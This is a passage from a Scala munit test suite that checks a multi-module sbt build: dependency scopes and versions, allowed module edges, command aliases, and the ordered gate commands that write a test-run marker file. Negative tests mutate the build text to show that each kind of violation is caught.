        (total != 6) -> s"expected exactly 6 gate-key writers, found $total",
        (inGateBlocks != total) -> "a gate-key writer exists outside the three gate commands"
      )
    ) ++ missing(stmts, Seq(markReset, markArm, gpPut, rcClear)).map(m =>
      s"expected gate-key writer is missing: $m"
    )
  }

  private def checkMarkerWriter(text: String): List[String] = {
    val lines = liveLines(text)
    val writers = lines.filter(_.contains(".last-test-run"))
    val inRecord = blockAt(lines, recordHeader).exists(_.contains(".last-test-run"))
    problemsWhen(
      Seq(
        (writers.size != 1) ->
          s"the marker path must appear on exactly one live line, found ${writers.size}",
        (writers.size == 1 && !inRecord) ->
          "the marker path must be written only by markTestRunRecord"
      )
    )
  }

  /** Every alias, by name. Each addCommandAlias call must be in the recognized form. */
  private val expectedAliases: Map[String, String] = Map(
    "fmt" -> "; scalafmtAll ; scalafmtSbt",
    "check" -> "markTestRun",
    "packageJobs" -> "; hadoop/assembly ; sparkAnalytics/assembly",
    "dockerLocal" -> "; services/assembly ; dockerLocalBuild"
  )

  private def checkAliases(text: String): List[String] = {
    val live = liveText(text)
    val raw = "addCommandAlias\\(".r.findAllIn(live).size
    val parsed = """addCommandAlias\(\s*"([^"]+)"\s*,\s*"([^"]*)"\s*\)""".r
      .findAllMatchIn(live)
      .map(m => m.group(1) -> m.group(2))
      .toList
    problemsWhen(
      Seq(
        (raw != parsed.size) ->
          (s"an addCommandAlias call is not in the recognized form " +
            s"($raw found, ${parsed.size} parsed)"),
        (parsed.map(_._1).sorted != expectedAliases.keys.toList.sorted) ->
          (s"aliases must be exactly ${expectedAliases.keys.toList.sorted}, " +
            s"found ${parsed.map(_._1)}"),
        (parsed.exists { case (n, t) => expectedAliases.get(n).exists(_ != t) }) ->
          s"an alias targets a different command: $parsed"
      )
    )
  }

  private def checkRegistration(text: String): List[String] = {
    val live = liveText(text)
    val commandsReg =
      ("""commands\s*\+\+=\s*Seq\(\s*markTestRunCommand\s*,\s*markTestRunGatePassedCommand\s*,""" +
        """\s*markTestRunRecordCommand\s*\)""").r
    val rootReg = """repoRoot\s*:=\s*baseDirectory\.value""".r
    problemsWhen(
      Seq(
        (commandsReg.findAllIn(live).size != 1) ->
          "the three markTestRun commands must be registered in one live commands line",
        (rootReg.findAllIn(live).size != 1) -> "repoRoot must be set from the root baseDirectory"
      )
    )
  }

  private def checkAggregate(text: String): List[String] = {
    val found = """\.aggregate\(([^)]*)\)""".r.findAllMatchIn(liveText(text)).map(_.group(1)).toList
    found match {
      case List(args) =>
        val names = args.split(",").map(_.trim).toList
        problemsWhen(
          Seq(
            (names.sorted != moduleNames.sorted) ->
              s"root .aggregate must list exactly the nine projects, found $names"
          )
        )
      case other =>
        List(s"expected exactly one root .aggregate(...), found ${other.size}")
    }
  }

  private def aggregateText(text: String): String =
    """\.aggregate\([^)]*\)""".r.findFirstIn(text).get

  private def mutateAggregate(from: String, to: String): String = {
    val aggregate = aggregateText(buildText)
    mutate(buildText, aggregate, mutate(aggregate, from, to))
  }

  // ---- Dependency scopes and the single JSON library and test framework -------------------------

  /** A dependency declared in build.sbt: organization, artifact, version text, and scope. */
  private case class Dep(org: String, artifact: String, version: String, scope: String)

  /** Every `"org" % "artifact" % <version>` with an optional `% <scope>`. The version is a quoted
    * literal or an identifier, so a literal such as "0.14" is parsed and then rejected.
    */
  private val depPattern: scala.util.matching.Regex =
    "\"([^\"]+)\"\\s*%%?\\s*\"([^\"]+)\"\\s*%\\s*(\"[^\"]*\"|[\\w.]+)(?:\\s*%\\s*(\\w+))?".r

  /** Every `"org" % "artifact"` pair, with or without a version. Must agree with depPattern. */
  private val pairPattern: scala.util.matching.Regex =
    "\"([^\"]+)\"\\s*%%?\\s*\"([^\"]+)\"".r

  private def dependencies(text: String): List[Dep] =
    depPattern
      .findAllMatchIn(liveText(text))
      .map { m =>
        Dep(m.group(1), m.group(2), m.group(3), Option(m.group(4)).getOrElse("Compile"))
      }
      .toList

  /** Required scope for each named artifact. */
  private val expectedScopes: Map[String, String] = Map(
    "hadoop-common" -> "Provided",
    "hadoop-mapreduce-client-core" -> "Provided",
    "hadoop-mapreduce-client-common" -> "Provided",
    "spark-core" -> "Provided",
    "spark-sql" -> "Provided",
    "log4j-core" -> "Runtime",
    "log4j-slf4j2-impl" -> "Runtime",
    "munit" -> "Test",
    "upickle" -> "Compile",
    "config" -> "Compile"
  )

  /** project/Dependencies.scala, the second coordinate file. Its declarations are checked together
    * with build.sbt by the scope, version, and family checks below.
    */
  private lazy val dependenciesText: String = read("project/Dependencies.scala")

  // A YAML artifact (for example jackson-dataformat-yaml) is not a second JSON library.
  private val jsonPattern: scala.util.matching.Regex = "(?i)json|pickle|circe|jackson|gson".r
  private def isJsonLibrary(artifact: String): Boolean =
    jsonPattern.findFirstIn(artifact).isDefined && !artifact.toLowerCase.contains("yaml")
  private val testFrameworkPattern: scala.util.matching.Regex =
    "(?i)scalatest|scalacheck|specs2|junit|munit|utest|weaver|minitest|zio-test".r

  /** The JSON library artifacts and the test framework artifacts declared in build.sbt. */
  private def families(
      text: String,
      depsFile: String = dependenciesText
  ): (Set[String], Set[String]) = {
    val names = dependencies(text + "\n" + depsFile).map(_.artifact)
    (
      names.filter(isJsonLibrary).toSet,
      names.filter(n => testFrameworkPattern.findFirstIn(n).isDefined).toSet
    )
  }

  /** Problems over the declarations in build.sbt text plus the Dependencies.scala text. */
  private def dependencyProblems(
      buildSbt: String,
      depsFile: String = dependenciesText
  ): List[String] = {
    val text = buildSbt + "\n" + depsFile
    val deps = dependencies(text)
    val pairs = pairPattern.findAllIn(liveText(text)).size
    // Every declaration of an expected artifact must carry the expected scope, and each expected
    // artifact is declared exactly once, so a later declaration cannot shadow an earlier one.
    val scopeProblems = expectedScopes.toList.flatMap { case (artifact, scope) =>
      val declared = deps.filter(_.artifact == artifact)
      if (declared.isEmpty) List(s"$artifact is not declared in build.sbt or Dependencies.scala")
      else
        problemsWhen(
          Seq(
            (declared.size > 1) ->
              s"$artifact is declared ${declared.size} times; it must be declared once"
          )
        ) ++ declared
          .filter(_.scope != scope)
          .map(d => s"$artifact has scope ${d.scope}, expected $scope")
    }
    val literalVersions = deps
      .filterNot(_.version.startsWith("Versions."))
      .map(d => s"${d.artifact} has version ${d.version}, not a Versions.* reference")
    val (json, tests) = families(text)
    val notProvided = deps
      .filter(d => d.org == "org.apache.hadoop" || d.org == "org.apache.spark")
      .filter(_.scope != "Provided")
      .map(_.artifact)
    scopeProblems ++ literalVersions ++ problemsWhen(
      Seq(
        (pairs != deps.size) ->
          s"$pairs artifact pairs but ${deps.size} declarations with a version were parsed",
        notProvided.nonEmpty ->
          s"Hadoop and Spark dependencies must be Provided, not: $notProvided",
        (json != Set("upickle")) -> s"the JSON library must be exactly upickle, found $json",
        (tests != Set("munit")) -> s"the test framework must be exactly munit, found $tests"
      )
    )
  }

  test("dependency scopes: Hadoop and Spark are Provided, log4j is Runtime, munit is Test") {
    assertEquals(dependencyProblems(buildText), Nil)
  }

  test("exactly one JSON library (upickle) and one test framework (munit) are declared") {
    assertEquals(families(buildText), (Set("upickle"), Set("munit")))
  }

  test("negative: a Hadoop dependency without Provided is rejected") {
    val text = mutate(
      buildText,
      "\"hadoop-common\" % Versions.hadoop % Provided",
      "\"hadoop-common\" % Versions.hadoop"
    )
    assert(dependencyProblems(text).nonEmpty, "a Compile-scoped Hadoop dependency was accepted")
  }

  test("negative: a Spark dependency without Provided is rejected") {
    val text = mutate(
      buildText,
      "\"spark-sql\" % Versions.spark % Provided",
      "\"spark-sql\" % Versions.spark"
    )
    assert(dependencyProblems(text).nonEmpty, "a Compile-scoped Spark dependency was accepted")
  }

  test("negative: log4j-core at Compile scope is rejected") {
    val text = mutate(
      buildText,
      "\"log4j-core\" % Versions.log4j % Runtime",
      "\"log4j-core\" % Versions.log4j"
    )
    assert(
      dependencyProblems(text).nonEmpty,
      "a Compile-scoped logging implementation was accepted"
    )
  }

  test("negative: munit at Compile scope is rejected") {
    val text = mutate(buildText, "\"munit\" % Versions.munit % Test", "\"munit\" % Versions.munit")
    assert(dependencyProblems(text).nonEmpty, "a Compile-scoped test framework was accepted")
  }

  test("negative: a second JSON library is rejected") {
    val text = buildText + "\nval circe = \"io.circe\" %% \"circe-core\" % Versions.upickle\n"
    assert(dependencyProblems(text).nonEmpty, "a second JSON library was accepted")
  }

  test("negative: a second test framework is rejected") {
    val text =
      buildText + "\nval scalatest = \"org.scalatest\" %% \"scalatest\" % Versions.munit % Test\n"
    assert(dependencyProblems(text).nonEmpty, "a second test framework was accepted")
  }

  test("negative: a Compile-scoped munit declared before the Test one is rejected") {
    val text = "val early = \"org.scalameta\" %% \"munit\" % Versions.munit\n" + buildText
    assert(dependencyProblems(text).nonEmpty, "an earlier Compile-scoped munit was accepted")
  }

  test("negative: a Compile-scoped log4j-core declared before the Runtime one is rejected") {
    val text = "val early = \"org.apache.logging.log4j\" % \"log4j-core\" % Versions.log4j\n" +
      buildText
    assert(dependencyProblems(text).nonEmpty, "an earlier Compile-scoped log4j-core was accepted")
  }

  test("negative: a Compile-scoped log4j-slf4j2-impl declared before the Runtime one is rejected") {
    val text =
      "val early = \"org.apache.logging.log4j\" % \"log4j-slf4j2-impl\" % Versions.log4j\n" +
        buildText
    assert(dependencyProblems(text).nonEmpty, "an earlier Compile-scoped binding was accepted")
  }

  test("negative: a duplicate declaration of an expected artifact is rejected") {
    val text = buildText + "\nval dup = \"org.scalameta\" %% \"munit\" % Versions.munit % Test\n"
    assert(dependencyProblems(text).nonEmpty, "a duplicate munit declaration was accepted")
  }

  test("negative: a dependency with a literal version is rejected") {
    val text = buildText + "\nval circe = \"io.circe\" %% \"circe-core\" % \"0.14\"\n"
    assert(dependencyProblems(text).nonEmpty, "a dependency with a literal version was accepted")
  }

  test("negative: scalacheck is counted as a second test framework") {
    val text =
      buildText + "\nval sc = \"org.scalacheck\" %% \"scalacheck\" % Versions.munit % Test\n"
    assert(dependencyProblems(text).nonEmpty, "scalacheck was not counted as a test framework")
  }

  test("rag depends on storageApi and not on storage") {
    val rag = projectEdges(buildText)("rag")
    assert(rag.contains("storageApi"), s"rag deps are $rag")
    assert(!rag.contains("storage"), s"rag must not depend on storage: $rag")
  }

  test("the module graph matches the expected edges") {
    assertEquals(checkEdges(buildText), Nil)
  }

  test("adversarial tests are aggregated with test helpers, Hadoop and Spark APIs, bounded heap") {
    val block = liveText(buildText).split("lazy val ").find(_.startsWith("adversarial ")).get
    assert(block.contains("core % \"compile->compile;test->test\""))
    assert(block.contains("hadoop % \"compile->compile;test->test\""))
    assert(block.contains("entityResolution % \"compile->compile;test->test\""))
    assert(block.contains("sparkAnalytics % \"compile->compile;test->test\""))
    assert(block.contains("storage % \"compile->compile;test->test\""))
    assert(block.contains("rag % \"compile->compile;test->test\""))
    assert(block.contains("services % \"compile->compile;test->test\""))
    val providedApis =
      "libraryDependencies ++= Seq(hadoopCommon, hadoopMapReduce, sparkCore, sparkSql)"
    assert(block.contains(providedApis), "adversarial must list the Provided Hadoop and Spark APIs")
    assert(block.contains("Test / javaOptions += \"-Xmx3g\""))
    assert(block.contains("Test / parallelExecution := false"))
    val removed = mutateAggregate("adversarial", "")
    assert(checkAggregate(removed).nonEmpty, "adversarial missing from aggregate was accepted")
  }

  test("the approved local runner uses the Hadoop version and is wired only into hadoop") {
    val declared =
      dependencies(dependenciesText).filter(_.artifact == "hadoop-mapreduce-client-common")
    assertEquals(
      declared.map(d => (d.org, d.version, d.scope)),
      List(("org.apache.hadoop", "Versions.hadoop", "Provided"))
    )
    val live = liveText(buildText)
    assertEquals("Dependencies\\.hadoopMapReduceClientCommon".r.findAllIn(live).size, 1)
    val block = live.split("lazy val ").find(_.startsWith("hadoop ")).get
    assert(block.contains("Dependencies.hadoopMapReduceClientCommon"))
    val removedScope = mutate(dependenciesText, "Versions.hadoop % Provided", "Versions.hadoop")
    assert(dependencyProblems(buildText, removedScope).nonEmpty)
  }

  // ---- project/Dependencies.scala (library coordinates only, Versions.* only) -----------------

  /** Problems in Dependencies.scala: no quoted version literal, no plugin, no floating marker. */
  private def dependenciesFileProblems(text: String): List[String] = {
    val live = liveText(text)
    problemsWhen(
      Seq(
        """"\d[^"\s]*"""".r.findFirstIn(live).isDefined ->
          "Dependencies.scala has a quoted version literal; use a Versions.* reference",
        live.contains("addSbtPlugin") -> "Dependencies.scala holds library coordinates only",
        live.contains("latest") -> "Dependencies.scala mentions latest",
        (dependencies(live).isEmpty) -> "Dependencies.scala declares no coordinate"
      )
    ) ++ dependencies(live)
      .filterNot(_.version.startsWith("Versions."))
      .map(d => s"${d.artifact} has version ${d.version}, not a Versions.* reference")
  }

  test("Dependencies.scala has only Versions.* references and no quoted version literal") {
    assertEquals(dependenciesFileProblems(dependenciesText), Nil)
  }

  test("negative: a quoted version literal in Dependencies.scala is rejected") {
    val text = mutate(dependenciesText, "Versions.typesafeConfig", "\"1.4.9\"")
    assert(dependenciesFileProblems(text).nonEmpty, "a literal version was accepted")
    assert(dependencyProblems(buildText, text).nonEmpty, "the dependency check missed a literal")
    val range = mutate(dependenciesText, "Versions.typesafeConfig", "\"1.4.+\"")
    assert(dependenciesFileProblems(range).nonEmpty, "a floating literal was accepted")
  }

  test("negative: a plugin coordinate in Dependencies.scala is rejected") {
    val text = dependenciesText + "\naddSbtPlugin(\"a\" % \"b\" % Versions.sbtAssembly)\n"
    assert(dependenciesFileProblems(text).nonEmpty, "a plugin in Dependencies.scala was accepted")
  }

  test("typesafe config is declared once, Compile scope, wired only into core") {
    val live = liveText(buildText)
    assertEquals("Dependencies\\.typesafeConfig".r.findAllIn(live).size, 1)
    val coreBlock = live.split("lazy val ").toList.filter(_.startsWith("core ")).mkString
    assert(coreBlock.contains("Dependencies.typesafeConfig"), "core does not use typesafeConfig")
    val declared = dependencies(dependenciesText).filter(_.artifact == "config")
    assertEquals(
      declared.map(d => (d.org, d.version, d.scope)),
      List(("com.typesafe", "Versions.typesafeConfig", "Compile"))
    )
  }

  test("negative: a YAML artifact is not counted as a second JSON library") {
    val yaml = dependenciesText +
      "\nval y = \"com.fasterxml.jackson.dataformat\" % \"jackson-dataformat-yaml\" % Versions.log4j\n"
    assertEquals(families(buildText, yaml)._1, Set("upickle"))
    val json = dependenciesText + "\nval j = \"io.circe\" %% \"circe-core\" % Versions.log4j\n"
    assert(families(buildText, json)._1 != Set("upickle"), "circe was not counted")
  }

  test("negative: rag depending on storage is rejected") {
    val ragOnStorage = mutate(
      buildText,
      "lazy val rag = (project in file(\"modules/rag\"))\n  .dependsOn(core, storageApi)",
      "lazy val rag = (project in file(\"modules/rag\"))\n  .dependsOn(core, storage)"
    )
    assert(checkEdges(ragOnStorage).nonEmpty, "rag -> storage edge was accepted")
  }

  test("negative: services depending on storage is rejected") {
    val servicesOnStorage =
      mutate(buildText, ".dependsOn(core, rag)", ".dependsOn(core, rag, storage)")
    assert(checkEdges(servicesOnStorage).nonEmpty, "services -> storage edge was accepted")
  }

  test("negative: a second chained .dependsOn(storage) on rag is rejected") {
    val chained = mutate(
      buildText,
      "lazy val rag = (project in file(\"modules/rag\"))\n  .dependsOn(core, storageApi)",
      "lazy val rag = (project in file(\"modules/rag\"))\n  .dependsOn(core, storageApi)\n" +
        "  .dependsOn(storage)"
    )
    val problems = checkEdges(chained)
    assert(problems.nonEmpty, "a chained .dependsOn(storage) on rag was accepted")
    assert(problems.exists(_.contains("rag")), s"the chained edge was not named: $problems")
  }

  test("storage is reached only by the test-only adversarial project, with test-helper scope") {
    assertEquals(storageEdgeProblems(buildText), Nil)
    val edges = projectEdges(buildText)
    assert(!edges("rag").contains("storage"), s"rag must not depend on storage: ${edges("rag")}")
    assert(!edges("services").contains("storage"), "services must not depend on storage")
  }

  private val adversarialStorageEdge = "storage % \"compile->compile;test->test\""

  test("negative: the adversarial storage edge without the test-helper scope is rejected") {
    val unscoped = mutate(buildText, adversarialStorageEdge, "storage")
    assert(storageEdgeProblems(unscoped).nonEmpty, "an unscoped storage edge was accepted")
    val testOnly = mutate(buildText, adversarialStorageEdge, "storage % \"test->test\"")
    assert(storageEdgeProblems(testOnly).nonEmpty, "a different storage scope was accepted")
  }

  test("negative: removing the adversarial storage edge is rejected") {
    val removed = mutate(buildText, ",\n    " + adversarialStorageEdge, "")
    assert(storageEdgeProblems(removed).nonEmpty, "a missing adversarial -> storage was accepted")
    assert(checkEdges(removed).nonEmpty, "the module graph without the storage edge was accepted")
  }

  test("negative: a production module depending on storage is rejected") {
    val sparkOnStorage = mutate(
      buildText,
      "lazy val sparkAnalytics = (project in file(\"modules/spark\"))\n  .dependsOn(core)",
      "lazy val sparkAnalytics = (project in file(\"modules/spark\"))\n  .dependsOn(core, storage)"
    )
    assert(storageEdgeProblems(sparkOnStorage).nonEmpty, "sparkAnalytics -> storage was accepted")
    val servicesOnStorage =
      mutate(buildText, ".dependsOn(core, rag)", ".dependsOn(core, rag, storage % Test)")
    assert(storageEdgeProblems(servicesOnStorage).nonEmpty, "services -> storage was accepted")
  }

  private val adversarialRagEdge = "rag % \"compile->compile;test->test\""

  test("rag is reached only by services and the test-only adversarial project; no storage") {
    assertEquals(ragEdgeProblems(buildText), Nil)
    val edges = projectEdges(buildText)
    assert(!reachable(edges, "rag").contains("storage"), s"rag reaches storage: $edges")
    assert(!reachable(edges, "services").contains("storage"), s"services reaches storage: $edges")
    assert(reachable(edges, "adversarial").contains("rag"), "adversarial does not reach rag")
  }

  test("negative: the adversarial rag edge without the test-helper scope is rejected") {
    val unscoped = mutate(buildText, adversarialRagEdge, "rag")
    assert(ragEdgeProblems(unscoped).nonEmpty, "an unscoped rag edge was accepted")
    val testOnly = mutate(buildText, adversarialRagEdge, "rag % \"test->test\"")
    assert(ragEdgeProblems(testOnly).nonEmpty, "a different rag scope was accepted")
  }

  test("negative: removing the adversarial rag edge is rejected") {
    val removed = mutate(buildText, ",\n    " + adversarialRagEdge, "")
    assert(ragEdgeProblems(removed).nonEmpty, "a missing adversarial -> rag was accepted")
    assert(checkEdges(removed).nonEmpty, "the module graph without the rag edge was accepted")
  }

  test("negative: rag reaching storage, directly or through a production module, is rejected") {
    val ragBlock =
      "lazy val rag = (project in file(\"modules/rag\"))\n  .dependsOn(core, storageApi)"
    val direct =
      mutate(buildText, ragBlock, ragBlock.replace("storageApi)", "storageApi, storage)"))
    assert(ragEdgeProblems(direct).nonEmpty, "rag -> storage was accepted")
    // Indirect: storageApi -> storage would make rag (and services) reach storage transitively.
    val apiBlock =
      "lazy val storageApi = (project in file(\"modules/storage-api\"))\n  .dependsOn(core)"
    val indirect = mutate(buildText, apiBlock, apiBlock.replace("(core)", "(core, storage)"))
    assert(ragEdgeProblems(indirect).nonEmpty, "rag reaching storage transitively was accepted")
  }

  test("negative: a production module other than services depending on rag is rejected") {
    val sparkBlock =
      "lazy val sparkAnalytics = (project in file(\"modules/spark\"))\n  .dependsOn(core)"
    val sparkOnRag = mutate(buildText, sparkBlock, sparkBlock.replace("(core)", "(core, rag)"))
    assert(ragEdgeProblems(sparkOnRag).nonEmpty, "sparkAnalytics -> rag was accepted")
  }

  test("negative: a published adversarial project is rejected") {
    val adversarialName = "name := \"scholarchain-adversarial\","
    val published =
      mutate(buildText, adversarialName + "\n    publish / skip := true,", adversarialName)
    assert(storageEdgeProblems(published).nonEmpty, "a published adversarial project was accepted")
  }

  test("negative: a dependsOn appended after the root block is rejected") {
    val stray = buildText + "\nlazy val stray = (project in file(\".\")).dependsOn(storage)\n"
    assert(checkEdges(stray).nonEmpty, "a dependsOn after the root block was accepted")
  }

  test("negative: a dependsOn inserted into the root block is rejected") {
    val aggregate = aggregateText(buildText)
    val inRoot = mutate(
      buildText,
      aggregate,
      aggregate + "\n  .dependsOn(storage)"
    )
    assert(checkEdges(inRoot).nonEmpty, "a dependsOn inside the root block was accepted")
  }

  test("negative: a module missing from the aggregate is rejected") {
    val noStorageApi = mutateAggregate("storageApi,", "")
    assert(checkAggregate(noStorageApi).nonEmpty, "storageApi missing from aggregate was accepted")
  }

  test("gateCommands is exactly the ordered gate: format, compile, modules, meta-build, return") {
    assertEquals(checkGateList(buildText), Nil)
  }

  test("negative: gate list rejects a dropped step") {
    val synthetic =
      "lazy val gateCommands: Seq[String] = Seq(\n  \"scalafmtCheckAll\",\n  \"Test/compile\"\n)"
    assert(checkGateList(synthetic).nonEmpty)
  }

  test("markTestRun creates the nonce, clears, arms, queues, and returns, in order") {
    assertEquals(checkMarkTestRun(buildText), Nil)
  }

  test("markTestRunGatePassed checks the nonce and the queue before it sets the mark") {
    assertEquals(checkGatePassed(buildText), Nil)
  }

  test("markTestRunRecord clears the key before the write, then writes from the root") {
    assertEquals(checkRecord(buildText), Nil)
  }

  test("every gate-key writer is inside the three gate commands, and there are six") {
    assertEquals(checkKeyWriters(buildText), Nil)
  }

  test("the marker path has exactly one writer, inside markTestRunRecord") {
    assertEquals(checkMarkerWriter(buildText), Nil)
  }

  test("aliases are exactly fmt, check (to markTestRun), packageJobs, and dockerLocal") {
    assertEquals(checkAliases(buildText), Nil)
  }

  test("the three commands are registered and repoRoot comes from the root base") {
    assertEquals(checkRegistration(buildText), Nil)
  }

  test("the root aggregates exactly the nine projects, by identifier") {
    assertEquals(checkAggregate(buildText), Nil)
  }

  test("negative: markTestRun rejects a commented header, a fixed nonce, a reorder, and a dup") {
    val commented = mutate(buildText, markHeader, "// " + markHeader)
    assert(checkMarkTestRun(commented).nonEmpty, "commented-out header was accepted")
    val fixed = mutate(buildText, markNonce, "val nonce = \"fixed\"")
    assert(checkMarkTestRun(fixed).nonEmpty, "fixed nonce was accepted")
    val reordered = swapLines(buildText, markReset, markArm)
    assert(checkMarkTestRun(reordered).nonEmpty, "reordered clear and arm was accepted")
    val dup = mutate(buildText, markArm, markReset + "\n  " + markArm)
    assert(checkMarkTestRun(dup).nonEmpty, "duplicate clear was accepted")
  }

  test("negative: markTestRun rejects an inline step and dead code") {
    val inline = mutate(buildText, markQueue, markQueue + "\n  Command.process(\"test\", state)")
    assert(checkMarkTestRun(inline).nonEmpty, "inline step was accepted")
    val dead = mutate(buildText, markSteps, "if (false) { () }\n  " + markSteps)
    assert(checkMarkTestRun(dead).nonEmpty, "dead branch was accepted")
  }

  test("negative: gatePassed rejects a commented set, a reorder, and a removed nonce check") {
    val commented = mutate(buildText, gpPut, "// " + gpPut)
    assert(checkGatePassed(commented).nonEmpty, "commented mark set was accepted")
    val reordered = swapLines(buildText, gpCond, gpPut)
    assert(checkGatePassed(reordered).nonEmpty, "mark set before the check was accepted")
    val noNonce = mutate(buildText, gpCond, "true")
    assert(checkGatePassed(noNonce).nonEmpty, "removed nonce check was accepted")
  }

  test("negative: record rejects a clear after the write, a removed clear, and no verify") {
    val clearAfterWrite = swapLines(buildText, rcClear, rcWrite)
    assert(checkRecord(clearAfterWrite).nonEmpty, "clear after the write was accepted")
    val removedClear = mutate(buildText, rcClear, "val cleared = state")
    assert(checkRecord(removedClear).nonEmpty, "removed clear was accepted")
    val noVerify = mutate(buildText, rcRequire, "require(true, \"no verify\")")
    assert(checkRecord(noVerify).nonEmpty, "removed verify was accepted")
    val base = mutate(buildText, "LocalRootProject / repoRoot", "ThisBuild / baseDirectory")
    assert(checkRecord(base).nonEmpty, "baseDirectory marker path was accepted")
  }

  test("negative: an extra gate-key writer, anywhere, is rejected") {
    val extra = buildText + "\nlazy val extra = state.put(gateVerifiedKey, \"x\")\n"
    assert(checkKeyWriters(extra).nonEmpty, "extra gate-key writer was accepted")
    val commentOnly = buildText + "\n// lazy val extra = state.put(gateVerifiedKey, \"x\")\n"
    assertEquals(checkKeyWriters(commentOnly), Nil, "a commented writer must not count")
  }

  test("negative: a second marker writer is rejected") {
    val second = buildText + "\nlazy val extra = \"x/.last-test-run\"\n"
    assert(checkMarkerWriter(second).nonEmpty, "second marker writer was accepted")
  }

  test("negative: a second check alias, a new alias, or an alias to another command is rejected") {
    val second = buildText + "\naddCommandAlias(\"check\", \"markTestRunRecord\")\n"
    assert(checkAliases(second).nonEmpty, "second check alias was accepted")
    val added = buildText + "\naddCommandAlias(\"extra\", \"test\")\n"
    assert(checkAliases(added).nonEmpty, "an extra alias was accepted")
    val other = mutate(buildText, "\"check\", \"markTestRun\"", "\"check\", \"test\"")
    assert(checkAliases(other).nonEmpty, "alias to another command was accepted")
  }

  test("negative: registration rejects a dropped command and a commented registration") {
    val dropped = mutate(buildText, "markTestRunGatePassedCommand, ", "")
    assert(checkRegistration(dropped).nonEmpty, "dropped command was accepted")
    val commented = mutate(buildText, "commands ++= Seq(", "// commands ++= Seq(")
    assert(checkRegistration(commented).nonEmpty, "commented registration was accepted")
  }

  test("negative: aggregate rejects a missing module and a near-miss identifier") {
    val missingRag = mutateAggregate("rag,", "")
    assert(checkAggregate(missingRag).nonEmpty, "missing module was accepted")
    val nearMiss = mutateAggregate("rag,", "ragx,")
    assert(checkAggregate(nearMiss).nonEmpty, "near-miss identifier was accepted")
  }
}
